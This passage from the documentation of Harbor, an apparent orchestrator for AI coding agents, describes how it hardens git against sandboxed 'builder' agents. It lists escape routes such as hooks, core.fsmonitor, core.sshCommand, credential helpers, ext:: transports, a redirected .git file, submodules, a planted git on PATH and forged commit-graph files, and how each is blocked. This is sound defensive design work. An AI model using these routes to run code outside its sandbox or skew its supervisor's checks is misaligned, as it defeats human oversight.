`worktrees/<name>/` directory. The shared `config`, `hooks/`, `info/` and
`modules/` stay read-only, because Harbor and you run git in that repository
outside the sandbox, and a builder that could edit them could make git run its
code there (a hook, `core.fsmonitor`, `core.sshCommand`, a credential helper or
a filter driver). One visible effect: `git push -u` from a builder pushes but
cannot record the upstream in the shared config, and git prints an error for
that part. Harbor's own git commands also run with repository hooks and
`core.fsmonitor` turned off (`-c core.hooksPath=/dev/null -c
core.fsmonitor=false`), so a hook you installed in the project repository does
not run when Harbor creates, checks or removes a ticket worktree. They also
refuse `ext::` transports and replacement objects, run with every `GIT_*`
variable removed and `GIT_CONFIG_NOSYSTEM=1`, and get none of Harbor's
credentials (only `PATH`, `HOME`, the user name and the locale). The exceptions are
`git fetch` and `git worktree add` in your checkout, which keep your system
config and GitHub token so your credential helper and Git LFS still work.
Before Harbor runs git inside a ticket worktree (the blocker ladder's diff,
worktree checks and cleanup, the watchdog, `harbor workflow check`), it reads
the worktree's `.git` file and fails closed unless it names
`<repo>/.git/worktrees/<name>`, whose `commondir` leads back to the project's
git directory and whose `gitdir` leads back to that worktree. It also fails
closed if that admin directory has a `config.worktree` file. Git then runs with `GIT_DIR`,
`GIT_COMMON_DIR` and `GIT_WORK_TREE` pinned to those checked paths, so a
builder that points `.git` at a git directory of its own cannot make Harbor
read that directory's config. Harbor's git also never enters a submodule
(`--ignore-submodules=dirty` on every `status` and `diff`, plus
`submodule.recurse=false` and `fetch.recurseSubmodules=false`), because a
submodule a builder adds is a repository whose config is the builder's. An
added or changed submodule commit is still reported; changes inside a
submodule's files are not. Empty and relative `PATH` entries, and entries
inside the worktree, are dropped from git's environment, so a `git` the
builder planted is never the one that runs. Commit-graph files, which a builder
can write, are not used (`core.commitGraph=false`), so they cannot move the
merge base of the blocker ladder's diff. If a run's worktree has no readable
`.git` file, the blocker ladder refuses the blocker instead of trusting the
builder's own list of touched paths, and reports it to you. No setup is
needed. Verified on macOS with Codex CLI 0.170.0's seatbelt (`codex sandbox`)
against a throwaway repository; the Claude sandbox and Linux were checked
through the generated settings only.

## Verification map

| Area | Primary files | Scenario tests |
| --- | --- | --- |
| Project workflow and models | config/workflow.py, config/projects.py, onboard.py | test_workflow_config.py, test_onboard.py, test_runtime_resources.py |
| Readiness, hooks, checks | readiness.py, hooks.py, checks.py, workflow_cli.py | test_readiness.py, test_hooks.py, test_parallel_checks.py, test_workflow_fresh_context.py |
| First Mate recovery | first_mate_recovery.py, supervisor.py | test_first_mate_recovery.py |
| Watchdog | watchdog.py, db.py | test_watchdog.py |
| Bounded decisions | unblock.py, decision_policy.py, risk_evidence.py | test_decision_policy.py, test_blocker_recovery.py, test_workflow_evidence.py |
| Cleanup | workflow_lifecycle.py, worktree.py | test_workflow_cleanup_policy.py, test_merge_cleanup.py |
| Device and browser proof | config/workflow.py, runner/claude.py, device_proof.py, device_boot.py, readiness.py, cli.py | test_device_proof.py |
| Claude builder file tools, extra hosts, `/tmp` | config/workflow.py, runner/claude.py, cli.py | test_claude_builder_file_tools.py, test_claude_workflow_permissions.py |
| Dependency installs before each turn | dependencies.py, runner/codex.py, worktree.py, cli.py, config/workflow.py, facts/remediation.py, install_sandbox.py | test_pre_turn_install.py, test_pre_turn_install_scripts.py |

Run `uv run pytest`, `uv run python -m compileall -q src tests` and `uv build`.
The tests use mock external tickets and real local subprocesses and Git
worktrees. They are not evidence of a live Linear-to-merge run.
